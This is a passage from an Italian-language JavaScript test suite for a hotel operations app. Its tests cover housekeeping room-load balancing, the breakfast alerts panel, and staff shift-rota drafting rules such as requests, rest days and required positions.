    var h = hkpMonthlyCameriereHtml('sa', null, 'al SoulArt', null);
    var idx = function (nome) { var m = h.match(new RegExp(nome + '<[\\s\\S]*?indice di carico ([0-9,]+)')); return m ? m[1] : '—'; };
    // Mese passato e intero: anche il G4 entra (LC 0,5 + 2 = 2,5 su 2 giorni).
    var _min = HK_IDX_MIN_GG; HK_IDX_MIN_GG = 1;      // qui le persone hanno 1-2 giorni
    var h1 = hkpMonthlyCameriereHtml('sa', null, 'al SoulArt', null);
    HK_IDX_MIN_GG = _min;
    ok('Riepilogo: indice anche con 1-2 giorni', /indice di carico/.test(h), true);
    h = h1;
    ok('Riepilogo: stessi numeri del calcolo per persona', idx('Matarese') + ' · ' + idx('Cavaliere') + ' · ' + idx('Roberta'), '3,3 · 1,3 · 0,5');
    ok('Riepilogo Boutique: niente indice', /indice di carico/.test(hkpMonthlyCameriereHtml('sa', null, 'al Boutique', null, null, 'bou')), false);
    // Totale settimana e mese: niente gruppi di camere, solo persone.
    var src = String(renderHkWeekViewContainer);
    ok('Totale settimana: da lunedì a oggi', /_hkIndicePersone\(lun,oggi\)/.test(src), true);
    ok('Totale mese: dal 1° a oggi', /_hkIndicePersone\(p1Sel,fineSel\)/.test(src) && /fineSel=_hkMeseSel\?[^;]*:oggi;/.test(src), true);
    // Novembre 2026 ricostruito dai backup: vale più del registro, che non lo sovrascrive.
    HK_MESE_STORICO = _sto;
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2026-11-08': { m: 8, a: 8 } }));
    ok('i giorni ricostruiti dai backup valgono più del registro', _hkMese()['2026-11-08'].m + '·' + _hkMese()['2026-11-08'].a, '10·11');
    ok('e hanno le camere (San Liborio compreso)', _hkMese()['2026-11-08'].P.indexOf('Liborio') >= 0 && _hkMese()['2026-11-08'].F.length > 0, true);
    // Il registro si aggiorna anche caricando il Piano, non solo aprendo il Bilanciamento (8, 11, 25 e 27/11).
    ok('il caricamento del Piano registra il giorno', /_hkMeseRegistra/.test(String(pianoSetLoaded)), true);
  } finally {
    HK_MESE_STORICO = _sto; hkpNCurMon = _cur;
    delete _hkpNdata['sa_2025-05'];
    try { if (prima === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, prima); } catch (e) {}
  }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: giorni e settimana insieme (29/11/2026)');
// QM («tutti e due»): si propone una mossa se rende i giorni più pari senza peggiorare la settimana
// oltre 2 (il peso di una partenza), oppure se avvicina la settimana senza peggiorare i giorni.
// G3 come il martedì del QM: partenze pari (2 · 1), carico storto (Matarese 5 · Altre 2). Riportare
// la partenza di Art 5 alle Altre (Art 16 libera) lo raddrizza; la settimana peggiora di 4 per
// costruzione o di 2, a seconda del carico che le Altre hanno già negli altri giorni. Camere inventate.
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx;
  var fai = function (altreExtra) {
    var base = new Date(); base.setHours(12, 0, 0, 0);
    var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
      var d = new Date(base); d.setDate(base.getDate() + i);
      return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
    ['Art 5', 'Art 6', 'Art 14'].forEach(function (r) { G[2].soulart.arrivi.push(r); G[3].soulart.partenze.push(r); });
    G[2].soulart.arrivi.push('Art 7'); G[3].soulart.fermate.push('Art 7'); G[4].soulart.partenze.push('Art 7');
    G[3].soulart.arrivi.push('Art 15'); G[4].soulart.partenze.push('Art 15');
    // Carico già delle Altre negli altri giorni: fermate in G5 (Art 17, 18, …), partenza in G6.
    altreExtra.forEach(function (r) { G[4].soulart.arrivi.push(r); G[5].soulart.fermate.push(r); G[6].soulart.partenze.push(r); });
    var tipi = {}; ['Art 5', 'Art 6', 'Art 7', 'Art 14', 'Art 15', 'Art 16'].concat(altreExtra).forEach(function (r) { tipi[r] = 'AS SUP'; });
    return { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  };
  pianoGetGiornoIdx = function () { return 0; };
  var daArt5 = function (c) { return c.mosse.some(function (x) { return x.from === 'Art 5'; }); };
  try {
    pianoData = fai([]);
    var c = hkSuggestMoves(10, null, 'carico');
    ok('il caso di prova: G3 partenze 2 · 1, carico 5 · 2', c.giorni[3].pM + '·' + c.giorni[3].pA + ' ' + c.giorni[3].cM + '·' + c.giorni[3].cA, '2·1 5·2');
    ok('settimana Matarese +3: raddrizzare G3 la porta ad Altre +1 → proposto', daArt5(c), true);
    // Altre con 2 camere in più (G5 −2, G6 −4): settimana −3; raddrizzare G3 la porta a −7: peggiora di 4.
    pianoData = fai(['Art 17', 'Art 18']);
    c = hkSuggestMoves(10, null, 'carico');
    // Raddrizzare un giorno storto viene prima della settimana (QM, 29/11/2026: martedì 1/12 a
    // 7,5 · 4, «se sposti 22 in 21 risolvi»; Compass lo scartava perché la settimana passava da
    // −0,5 a −4,5). Qui G3 è a 3 di differenza: Art 5 → Art 16 lo porta in pari anche se la
    // settimana va da −3 a −7.
    ok('giorno storto oltre 2: si raddrizza anche se la settimana si sposta di 4',
       c.mosse.some(function (x) { return x.from === 'Art 5' && (x.raddrizza || []).indexOf(3) >= 0 && Math.abs(x.settimana.a) - Math.abs(x.settimana.da) > 2; }), true);
    ok('ogni mossa proposta rispetta una delle tre regole', c.mosse.every(function (x) {
      var w = Math.abs(x.settimana.da) - Math.abs(x.settimana.a), d = x.giorniMeglio;
      return (x.raddrizza || []).length > 0 || (d >= 0.5 - 1e-9 && w >= -2 - 1e-9) || (w >= 0.5 - 1e-9 && d >= -1e-9); }), true);
    ok('nessun giorno finisce più storto di prima (oltre 2)', c.mosse.every(function (x) {
      return Object.keys(x.giorni).every(function (k) { var g = x.giorni[k];
        return Math.abs(g.aC[0] - g.aC[1]) <= Math.max(Math.abs(g.daC[0] - g.daC[1]), 2) + 1e-9; }); }), true);
    // Altre con 1 camera in più: settimana 0; raddrizzare G3 la porta a −4... oltre 2 → no; con −2 sì:
    pianoData = fai(['Art 17']);
    c = hkSuggestMoves(10, null, 'carico');
    ok('se la peggiora di 2 al massimo → proposto, e l\'esito lo dice', daArt5(c) && c.mosse.filter(function (x) { return x.from === 'Art 5'; })[0].giorniMeglio > 0, true);
    // Raddrizzare un giorno non deve rovinarne un altro. G3: Matarese 3 partenze (Art 5, 6, 7),
    // Altre solo la fermata di Art 15 → 6 · 1. G2: Matarese le fermate di Art 5 e 7 (2), Altre la
    // partenza di Art 18 e la fermata di Art 15 (3). Spostare Art 5 (o 7) raddrizza G3 ma porta G2 da
    // 1 a 3 di differenza: no. Spostare Art 6 (arriva G2) raddrizza G3 senza toccare G2: sì.
    var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
      var d = new Date(); d.setHours(12, 0, 0, 0); d.setDate(d.getDate() + i);
      return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
    ['Art 5', 'Art 7'].forEach(function (r) { G[1].soulart.arrivi.push(r); G[2].soulart.fermate.push(r); G[3].soulart.partenze.push(r); });
    G[2].soulart.arrivi.push('Art 6'); G[3].soulart.partenze.push('Art 6');
    G[1].soulart.arrivi.push('Art 18'); G[2].soulart.partenze.push('Art 18');
    G[1].soulart.arrivi.push('Art 15'); G[2].soulart.fermate.push('Art 15'); G[3].soulart.fermate.push('Art 15'); G[4].soulart.partenze.push('Art 15');
    var tipi2 = {}; ['Art 5', 'Art 6', 'Art 7', 'Art 15', 'Art 16', 'Art 18'].forEach(function (r) { tipi2[r] = 'AS SUP'; });
    pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi2 };
    c = hkSuggestMoves(10, null, 'carico');
    ok('il secondo caso: G3 carico 6 · 1, G2 2 · 3', c.giorni[3].cM + '·' + c.giorni[3].cA + ' ' + c.giorni[2].cM + '·' + c.giorni[2].cA, '6·1 2·3');
    ok('raddrizzare G3 spostando Art 6 (non tocca G2) → proposto', c.mosse.some(function (x) { return x.from === 'Art 6'; }), true);
    // (Scambiare Art 5 o 7 con Art 18, che parte G2, invece va bene: G2 resta a 1 di differenza.)
    ok('raddrizzare G3 rovinando G2 (Art 5 → Art 16) → non proposto', c.mosse.some(function (x) { return x.tipo === 'sposta' && (x.from === 'Art 5' || x.from === 'Art 7'); }), false);
    ok('nessuna proposta rovina un altro giorno', c.mosse.every(function (x) {
      return Object.keys(x.giorni).every(function (k) { var g = x.giorni[k];
        return Math.abs(g.aC[0] - g.aC[1]) <= Math.max(Math.abs(g.daC[0] - g.daC[1]), 2) + 1e-9; }); }), true);
  } finally { pianoData = _piano; pianoGetGiornoIdx = _oggi; }
})();

// Pannello App: aprendo gli Avvisi della Breakfast la pagina ci scorre (02/12/2026, QM).
sez('Pannello App: aprendo gli Avvisi la pagina scorre fino a loro');
(function(){
  var corpo={hidden:true,scrolled:null,scrollIntoView:function(o){this.scrolled=o;}},tasto={setAttribute:function(){}};
  var ge=document.getElementById,st=setTimeout,ba=_bkfBannerAltezzaTutte;
  document.getElementById=function(id){return id==='miniapp-avvisi-corpo'?corpo:id==='miniapp-avvisi-tasto'?tasto:null;};
  setTimeout=function(f){f();};_bkfBannerAltezzaTutte=function(){};
  try{
    miniappToggleAvvisi();
    ok('aperti: si vedono',                          corpo.hidden, false);
    ok('e la pagina scorre fino agli avvisi',        !!corpo.scrolled&&corpo.scrolled.block, 'start');
    corpo.scrolled=null;miniappToggleAvvisi();
    ok('chiusi: la pagina resta dov\'e\'',            corpo.scrolled, null);
  }finally{document.getElementById=ge;setTimeout=st;_bkfBannerAltezzaTutte=ba;}
})();

// Contatore degli Avvisi: una parte per pezzo, a capo dopo il puntino a meta' schermo (02/12/2026).
sez('Pannello App: contatore degli Avvisi a pezzi');
(function(){
  var el={innerHTML:'',textContent:'',style:{}},ge=document.getElementById,bb=_bkfBanner,o=_bkfOggi();
  var dom=(function(){var d=new Date();d.setDate(d.getDate()+3);return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0');})();
  document.getElementById=function(id){return id==='miniapp-avvisi-conta'?el:null;};
  try{
    _bkfBanner={};BKF_BANNER_TABS.forEach(function(x,i){_bkfBanner[x[0]]=i===0?{enabled:true,message:'Prova',programmati:[{message:'Dopo',dal:dom,al:dom}]}:{enabled:false,message:''};});
    miniappRenderContaAvvisi();
    ok('due pezzi col puntino in mezzo', el.innerHTML, '<span class="mac-p">1 attivo</span><span class="mac-sep"> · </span><span class="mac-p">1 programmato</span>');
  }finally{document.getElementById=ge;_bkfBanner=bb;}
})();

// Crea Turnazione (02/12/2026, prova in Compass). Nomi inventati dove non servono quelli dell'organico.
sez('Crea Turnazione: bozza, richieste, copia, Excel');
(function(){
  // Richieste ritirate dalle Preferenze: si tolgono dalla bozza (QM, 02/12/2026)
  (function(){
    const lun='2026-12-07',P=[{nome:'Rossi A.',rep:'fo'},{nome:'Verdi B.',rep:'fo'}];
    const r1={nome:'Rossi Anna',reparto:'Reception',preferenza:'Ferie',giornoRichiesto:'09/12/2026',ts:'t1'};
    const r2={nome:'Verdi Bruno',reparto:'Reception',preferenza:'Riposo',giornoRichiesto:'10/12/2026',ts:'t2'};
    const prova=(dati,dopo)=>{const l=[{id:'s|'+lun,tipo:'sett',lun,persone:P}];
      _tcAutoRichieste(l,lun,_tcRichieste([r1,r2],lun,P,new Set()));if(dopo)dopo(l);
      const n=_tcTogliRitirate(l,lun,dati,P,_tcRichieste(dati,lun,P,new Set()));return {n,c:_tcCelle(l,lun),ins:_tcInserite(l)};};
    let x=prova([r2]);
    ok('ritirata: la casella si svuota',                x.c['Rossi A.|2026-12-09'], undefined);
    ok('ritirata: l\'altra richiesta resta',             x.c['Verdi B.|2026-12-10'], 'RIPOSO RICHIESTO');
    ok('ritirata: il segno di inserita si toglie',      x.ins.has(_tcReqId(r1)), false);
    x=prova([r2],l=>_tcMettiCella(l,lun,'Rossi A.','2026-12-09','AG'));
    ok('ritirata ma cambiata dal FOM: resta',           x.c['Rossi A.|2026-12-09'], 'AG');
    const r1b=Object.assign({},r1,{ts:'t9'});
    x=prova([r1b,r2]);
    ok('ritirata ma c\'e\' un\'altra richiesta uguale: resta', x.c['Rossi A.|2026-12-09'], 'FERIE RICHIESTE');
    x=prova([r1,r2]);
    ok('nessuna ritirata: niente cambia',               x.n, 0);
    ok('solo con le Preferenze lette dal foglio',       /_tpFresco&&_tcTogliRitirate\(/.test(String(tcRender)), true);
    ok('il foglio accende _tpFresco solo se l\'elenco c\'e\'', /if\(Array\.isArray\(json\.richieste\)\)_tpFresco=true/.test(String(turniPrefLoad)), true);
  })();
  // Preferenze in tempo reale (QM, 02/12/2026)
  ok('Preferenze rilette ogni 20 secondi con la pagina aperta', TC_PREF_OGNI_MS<=20000, true);
  ok('schede larghe quanto la tabella del turno',     /_tcStringi\(\)/.test(String(_tcAdatta))&&/box\.style\.maxWidth=Math\.ceil\(/.test(String(_tcStringi)), true);
  ok('senza settimana: schede a tutta larghezza',     /if\(!t\|\|!pan\)\{box\.style\.maxWidth='';return;\}/.test(String(_tcStringi))&&/_tcStringi\(\)/.test(String(tcRender)), true);
  ok('pulsante «Aggiorna preferenze» nella bozza',    /onclick="tcAggiornaPref\(\)"/.test(String(tcRender)), true);
  ok('il pulsante rilegge davvero il foglio',          /await turniPrefLoad\(\)/.test(String(tcAggiornaPref)), true);
  ok('foglio che non risponde: lo dice',               /if\(!ok\)try\{cqAvviso\(/.test(String(tcAggiornaPref)), true);
  ok('turniPrefLoad dice se e\' riuscita',             /return Array\.isArray\(json\.richieste\);/.test(String(turniPrefLoad))&&/return false;\}/.test(String(turniPrefLoad)), true);
  ok('aprendo la pagina si rileggono subito',          /turniPrefLoad\(\)/.test(String(tcLoad)), true);
  ok('se il FOM scrive: solo le caselle, non tutta la griglia', /if\(_qmOccupato\(\)\)_tcRichiesteDalVivo\(\);else tcRender\(\);/.test(String(turniPrefLoad)), true);
  ok('se nulla e\' cambiato non si tocca niente',      /!_tpUguali/.test(String(turniPrefLoad)), true);
  ok('la casella col cursore non si tocca',            /if\(el===att\|\|el\.value===v\)return;/.test(String(_tcRichiesteDalVivo)), true);
  ok('dal vivo: anche le richieste ritirate',          /_tcTogliRitirate\(/.test(String(_tcRichiesteDalVivo))&&/_tcAutoRichieste\(/.test(String(_tcRichiesteDalVivo)), true);
  // Archivio dei turni dal 1 giugno in sola lettura (QM, 02/12/2026)
  (function(){
    const g=(data,sh,es)=>Object.assign({data,shifts:sh},es?{esclusi:es}:{});
    const arch={
      a:{giorni:[g('2026-05-31',{'Rossi A.':'R'}),g('2026-06-01',{'Rossi A.':'AG','Ditta B':'X','Anushka':'SOUL'},{'Neri C.':'P'}),g('2026-06-07',{'Rossi A.':'R'})]},
      b:{giorni:[g('2026-11-30',{'Rossi A.':'CG','Vuoto Z.':''})]}};
    const ar=_tcArchivio(arch,null);
    ok('archivio: dal 1 giugno, maggio fuori',         Object.keys(ar).sort().join(), '2026-06-01,2026-11-30');
    ok('archivio: giorno al suo posto (domenica)',     ar['2026-06-01']['Rossi A.'].join(','), 'AG,,,,,,R');
    ok('archivio: la Ditta resta fuori',               'Ditta B' in ar['2026-06-01'], false);
    ok('archivio: Anushka e\' EXTRA A.',                ar['2026-06-01']['EXTRA A.'][0], 'SOUL');
    ok('archivio: i messi da parte ci sono (Grasso)',  ar['2026-06-01']['Neri C.'][0], 'P');
    ok('archivio: chi non ha turni non c\'e\'',          'Vuoto Z.' in ar['2026-11-30'], false);
    const wd={giorni:[{date:new Date('2026-11-30T12:00:00'),shifts:{'Rossi A.':'NC'}}]};
    ok('il turno caricato vince sull\'archivio',        _tcArchivio(arch,wd)['2026-11-30']['Rossi A.'][0], 'NC');
    const bar=_tcArchBarra(ar,new Set(['2026-11-30']));
    // 05/12/2026: il planning caricato di una settimana in bozza si vede comunque, e la settimana
    // a cavallo del mese (30/11–06/12) sta sia in Novembre sia in Dicembre.
    ok('barra: anche la settimana gia\' in bozza',      /Novembre(?: 2026)? <span class="tc-chip-n">1</.test(bar), true);
    ok('barra: a cavallo del mese, anche nel secondo',  /Dicembre(?: 2026)? <span class="tc-chip-n">1</.test(bar), true);
    _tcArchMese='2026-12';
    ok('barra: Dicembre aperto mostra il 30/11',        /tcApriArch\('2026-11-30'\)/.test(_tcArchBarra(ar,new Set())), true);
    _tcArchMese=null;
    ok('tcRender non scarta l\'archivio di una settimana in bozza', /bozze\.has\(_tcArch\)/.test(String(tcRender)), false);
    ok('barra: un pulsante per mese',                  /tc-chip-mese[^>]*>Giugno(?: 2026)? <span class="tc-chip-n">1</.test(bar), true);
    ok('barra: mesi chiusi, settimane nascoste',       /tc-chip-arch/.test(bar), false);
    _tcArchMese='2026-06';
    ok('barra: mese aperto, le sue settimane',         /tcApriArch\('2026-06-01'\)/.test(_tcArchBarra(ar,new Set())) && !/tcApriArch\('2026-11-30'\)/.test(_tcArchBarra(ar,new Set())), true);
    _tcArchMese=null;
    ok('aprendo una settimana si apre il suo mese',     /_tcArchMese=lun\.slice\(0,7\)/.test(String(tcApriArch)), true);
    ok('il mese si chiude anche con una settimana aperta', /_tcArchMese=_tcArch/.test(String(_tcArchBarra)), false);
    ok('settimana d\'archivio: caselle non scrivibili', /readonly tabindex="-1"/.test(String(_tcArchHtml)) && !/onchange/.test(String(_tcArchHtml)), true);
    ok('settimana d\'archivio: numerino dei riposi',    /_tcRiposiFo\(persone,celle,giorni,_tcSettPrima\(/.test(String(_tcArchHtml)), true);
    ok('tcRender apre l\'archivio se scelto',           /if\(_tcArch\)\{box\.innerHTML=h\+_tcArchHtml\(/.test(String(tcRender)), true);
    ok('aprendo una bozza si lascia l\'archivio',       /_tcArch=null/.test(String(tcApri)), true);
  })();
  // Turno caricato → bozza (QM, 05/12/2026: «se carico un turno la griglia si deve aggiornare»)
  (function(){
    const lun='2026-12-07';
    const arch={x:{ts:500,giorni:[{data:'2026-12-07',shifts:{}}]},y:{ts:900,giorni:[{data:'2026-11-30',shifts:{}}]}};
    ok('caricato: segnatempo della settimana giusta',   _tcCaricatoTs(arch,lun), 500);
    const l=[{id:'c|'+lun+'|Rossi A.|2026-12-08',tipo:'cella',lun,nome:'Rossi A.',giorno:'2026-12-08',v:'RIPOSO RICHIESTO'},
             {id:'c|'+lun+'|Rossi A.|2026-12-09',tipo:'cella',lun,nome:'Rossi A.',giorno:'2026-12-09',v:'AG'}];
    const s={id:'s|'+lun,tipo:'sett',lun,persone:[{nome:'Rossi A.',rep:'fo'}]};
    const w={'Rossi A.':['CG','R','','','','',''],'Nuovo Z.':['','','','SOUL','','','']};
    ok('caricato: la prima volta si scrive',            _tcDaCaricato(l,s,w,500), true);
    const c=_tcCelle(l,lun);
    ok('caricato: casella vuota riempita',              c['Rossi A.|2026-12-07'], 'CG');
    ok('caricato: il planning vince sulla bozza',       c['Rossi A.|2026-12-08'], 'R');
    ok('caricato: casella vuota nel planning resta',    c['Rossi A.|2026-12-09'], 'AG');
    ok('caricato: chi manca si aggiunge',               s.persone.some(p=>p.nome==='Nuovo Z.')&&c['Nuovo Z.|2026-12-10']==='SOUL', true);
    _tcMettiCella(l,lun,'Rossi A.','2026-12-07','AC');
    ok('caricato: stesso caricamento, non si riscrive', _tcDaCaricato(l,s,w,500), false);
    ok('caricato: la correzione del FOM resta',         _tcCelle(l,lun)['Rossi A.|2026-12-07'], 'AC');
    ok('caricato: planning nuovo, si riscrive',         _tcDaCaricato(l,s,w,600)&&_tcCelle(l,lun)['Rossi A.|2026-12-07']==='CG', true);
    ok('tcRender scrive il turno caricato nella bozza', /_tcDaCaricato\(l,s,ar\[_tcSett\],_tcCaricatoTs\(/.test(String(tcRender)), true);
  })();
  // Richieste non accolte dal planning → rifiutate in automatico (QM, 05/12/2026)
  (function(){
    ok('accolta: riposo con R',                         _tcAccolta('RIPOSO','R'), true);
    ok('accolta: riposo con R RECUPERO',                _tcAccolta('RIPOSO','R RECUPERO 19/08'), true);
    ok('accolta: riposo con AG no',                     _tcAccolta('RIPOSO','AG'), false);
    ok('accolta: ferie',                                _tcAccolta('FERIE','FERIE')&&!_tcAccolta('FERIE','R'), true);
    ok('accolta: apertura con AC, non con CG',          _tcAccolta('RECEPTION APERTURA','AC')&&!_tcAccolta('RECEPTION APERTURA','CG'), true);
    ok('accolta: chiusura con CG',                      _tcAccolta('CHIUSURA','CG'), true);
    ok('accolta: turno preciso',                        _tcAccolta('AG','AG')&&!_tcAccolta('AG','AGX')&&!_tcAccolta('AG','CG'), true);
    ok('accolta: casella vuota in sospeso',             _tcAccolta('RIPOSO',''), null);
    ok('accolta: malattia non si giudica',              _tcAccolta('MALATTIA','AG'), null);
    const lun='2026-12-07',req=(nome,gg,pref)=>({nome,giornoRichiesto:gg+'/12/2026',preferenza:pref,ts:1});
    const dati=[req('Rossi Anna','08','RIPOSO'),req('Rossi Anna','09','RIPOSO'),req('Rossi Anna','10','FERIE'),req('Neri Carlo','08','RIPOSO'),req('Rossi Anna','11','RIPOSO')];
    const w={'Rossi A.':['','AG','R','','','','']};
    const l=[dati[2],dati[4]].map(r=>({id:'x|'+_tcReqId(r),tipo:'rifiuto',reqid:_tcReqId(r),ts:1}));
    _tcRifiutiDaCaricato(l,lun,w,dati);
    const rif=_tcRifiuti(l);
    ok('non accolta → rifiutata',                       rif.has(_tcReqId(dati[0])), true);
    ok('casella vuota → in sospeso',                    rif.has(_tcReqId(dati[1])), false);
    ok('rifiuto a mano non si tocca (anche in sospeso)', rif.has(_tcReqId(dati[2]))&&rif.has(_tcReqId(dati[4])), true);
    ok('fuori dal planning → in sospeso',               rif.has(_tcReqId(dati[3])), false);
    ok('rifiuto automatico segnato',                    l.find(x=>x.reqid===_tcReqId(dati[0])).auto, 1);
    w['Rossi A.'][1]='R';_tcRifiutiDaCaricato(l,lun,w,dati);
    ok('planning corretto → rifiuto automatico tolto',  _tcRifiuti(l).has(_tcReqId(dati[0])), false);
    ok('tcRender giudica le richieste col planning',    /_tcRifiutiDaCaricato\(l,_tcSett,/.test(String(tcRender)), true);
  })();
  // Riposi del Ricevimento (QM, 02/12/2026): un solo riposo una settimana → due nella successiva
  (function(){
    ok('R e\' riposo',                                _tcRiposo('R'), true);
    ok('RIPOSO RICHIESTO e\' riposo',                 _tcRiposo('riposo richiesto'), true);
    ok('R RICHIESTO e RIPOSO sono riposi',             _tcRiposo('R RICHIESTO')&&_tcRiposo(' riposo '), true);
    ok('i recuperi non contano nel giro 1-2-1',       ['RECUPERO RIPOSO','R RECUPERO 23/08','REC RIP','RIP.REC. DEL 11/07','P RIP SPOST AL 18/7'].some(_tcRiposo), false);
    ok('FERIE non e\' riposo',                         _tcRiposo('FERIE'), false);
    ok('MALATTIA non e\' riposo',                      _tcRiposo('MALATTIA'), false);
    ok('AC e RG non sono riposi',                     _tcRiposo('AC')||_tcRiposo('RG'), false);
    const lp='2026-11-30',lun='2026-12-07',G=_tcGiorni(lun);
    const P=[{nome:'Rossi A.',rep:'fo'},{nome:'Verdi B.',rep:'fo'},{nome:'Neri C.',rep:'fo'},{nome:'Gialli D.',rep:'hk'},{nome:'Presta P.',rep:'fo'}];
    const L=[{id:'s|'+lp,tipo:'sett',lun:lp,persone:P.slice(0,3)},
      {tipo:'cella',lun:lp,nome:'Rossi A.',giorno:'2026-12-02',v:'R'},
      {tipo:'cella',lun:lp,nome:'Verdi B.',giorno:'2026-11-30',v:'R'},{tipo:'cella',lun:lp,nome:'Verdi B.',giorno:'2026-12-03',v:'RIPOSO RICHIESTO'},
      {tipo:'cella',lun:lp,nome:'~extra',giorno:'2026-12-03',v:'R'},
      {tipo:'cella',lun:'2026-11-23',nome:'Neri C.',giorno:'2026-11-24',v:'R'}];
    const pr=_tcSettPrima(L,lun,null,{});
    ok('settimana prima dalla bozza: Rossi 1 riposo', pr['Rossi A.'].filter(_tcRiposo).length, 1);
    ok('settimana prima: Neri c\'era, 0 riposi',      pr['Neri C.'].filter(_tcRiposo).length, 0);
    ok('le deroghe ~ non sono persone',               '~extra' in pr, false);
    const r=_tcRiposiFo(P,{['Rossi A.|'+G[1]]:'R'},G,pr);
    ok('1 riposo prima → 2 questa settimana',        r['Rossi A.'].serve, 2);
    ok('…con 1 inserito ne manca 1',                  r['Rossi A.'].restano, 1);
    ok('2 riposi prima → 1 questa settimana',         r['Verdi B.'].serve, 1);
    ok('0 riposi prima → 1',                          r['Neri C.'].serve, 1);
    const N=[{nome:'Grieco V.',rep:'fo'}];
    ok('notturno: sempre 2, anche dopo 1 riposo',     _tcRiposiFo(N,{},G,{'Grieco V.':['R','','','','','','R']})['Grieco V.'].serve, 2);
    ok('notturno: sempre 2, anche senza settimana prima', _tcRiposiFo(N,{},G,null)['Grieco V.'].serve, 2);
    ok('solo Ricevimento',                            'Gialli D.' in r, false);
    ok('anche Presta (e Maddaloni) nel giro 1-2-1',   'Presta P.' in r, true);
    ok('settimana prima mancante: null, serve 1',     JSON.stringify(_tcRiposiFo(P,{},G,null)['Rossi A.']), '{"prima":null,"serve":1,"messi":0,"restano":1,"nott":false,"forz":null}');
    // senza bozza: dal turno caricato (anche con date come oggetti Date) o dall'archivio
    const wd={giorni:[{date:new Date('2026-12-01T12:00:00'),shifts:{'Rossi Anna':'R'}},{date:'2026-12-02T11:00:00.000Z',shifts:{'Rossi Anna':'AC'}}]};
    const pw=_tcSettPrima([],lun,wd,{});
    ok('turno caricato: trovato, nome lungo riconosciuto', _tcRiposiFo(P,{},G,pw)['Rossi A.'].serve, 2);
    const ar={x:{giorni:[{data:'2026-12-01',shifts:{'Rossi Anna':'R'}},{data:'2026-12-04',shifts:{'Rossi Anna':'R'}}]}};
    ok('archivio dei turni: 2 riposi → 1',            _tcRiposiFo(P,{},G,_tcSettPrima([],lun,null,ar))['Rossi A.'].serve, 1);
    ok('archivio di un\'altra settimana: non trovata', _tcSettPrima([],lun,null,{x:{giorni:[{data:'2026-11-20',shifts:{'Rossi Anna':'R'}}]}}), null);
    const pal=x=>(_tcRipHtml(x).match(/tc-rip-(si|no|piu)/g)||[]).map(c=>c.slice(7)).join(',');
    ok('pallini: uno per riposo dovuto, da inserire',   pal({prima:1,serve:2,messi:0,restano:2}), 'no,no');
    ok('pallini: Maddaloni con la R fissa → uno fatto e uno da fare', pal({prima:1,serve:2,messi:1,restano:1}), 'si,no');
    ok('pallini: tutti inseriti',                       pal({prima:1,serve:2,messi:2,restano:0}), 'si,si');
    ok('pallini: uno in piu\' col +',                    pal({prima:2,serve:1,messi:2,restano:-1}), 'si,piu');
    ok('il conto si legge passandoci sopra',            /title="settimana prima 1 riposo: questa settimana 2 · inseriti 1 · ne manca 1"/.test(_tcRipHtml({prima:1,serve:2,messi:1,restano:1})), true);
    ok('«notte» accanto ai notturni',                   /tc-nott/.test(_tcNomeHtml('Grieco V.'))&&!/tc-nott/.test(_tcNomeHtml('Rossi A.')), true);
    ok('pallini in fila col nome, senza float (Safari li sovrapponeva)', /tc-nome-r"><span class="tc-nome-n">/.test(String(tcRender))&&/tc-nome-r"><span class="tc-nome-n">/.test(String(_tcArchHtml)), true);
    ok('legenda dei pallini nelle due griglie',         /TC_RIP_LEGENDA/.test(String(tcRender))&&/TC_RIP_LEGENDA/.test(String(_tcArchHtml)), true);
    ok('il numerino e\' accanto al nome',              /tc-rip-box" data-rip=/.test(String(tcRender)), true);
    ok('il numerino si aggiorna scrivendo',           /rip=_tcRiposiOra\(l,s,celle\)[\s\S]*tc-rip-box\[data-rip\][\s\S]*_tcRipHtml\(rip\[/.test(String(_tcAggiornaMancanti)), true);
  })();
  // Presenze fondamentali (QM, 02/12/2026): mai mancare; niente tendina
  (function(){
    const g=['2026-12-07','2026-12-08'],pers=[{nome:'Rossi A.'},{nome:'Bianchi C.'},{nome:'Neri D.'}];
    const tutte={};TC_FONDAMENTALI.forEach((c,i)=>{tutte[(i%2?'Rossi A.':'Bianchi C.')+'|'+g[0]]='x';});
    const celle={'Rossi A.|2026-12-07':'AG','Bianchi C.|2026-12-07':'soul n','Neri D.|2026-12-07':'BKF GALL','Rossi A.|2026-12-08':'R','Fuori E.|2026-12-08':'AC'};
    const m=_tcMancanti(celle,pers,g);
    ok('fondamentali: sono 10',                      TC_FONDAMENTALI.length, 10);
    ok('AG presente non manca',                      m['2026-12-07'].indexOf('AG'), -1);
    ok('«soul n» vale SOUL N.',                       m['2026-12-07'].indexOf('SOUL N.'), -1);
    ok('SOUL N. non copre SOUL',                     m['2026-12-07'].indexOf('SOUL')>=0, true);
    ok('mancano le altre 7 il lunedi\'',             m['2026-12-07'].length, 7);
    ok('chi non e\' nella settimana non conta',      m['2026-12-08'].length, 10);
    const pieno={};TC_FONDAMENTALI.forEach((c,i)=>{pers.push({nome:'P'+i});pieno['P'+i+'|'+g[0]]=c;});
    ok('tutte assegnate: nessuna manca',             _tcMancanti(pieno,pers,[g[0]])[g[0]].length, 0);
    ok('niente tendina dei codici',                  /datalist|list="tcCodici"/.test(String(tcRender)), false);
    ok('l\'avviso si aggiorna scrivendo',            /_tcAggiornaMancanti\(\)/.test(String(tcCella)), true);
    // QM 02/12/2026: niente avviso a parte; la colonna del reparto resta rosata finche' mancano i suoi obbligatori
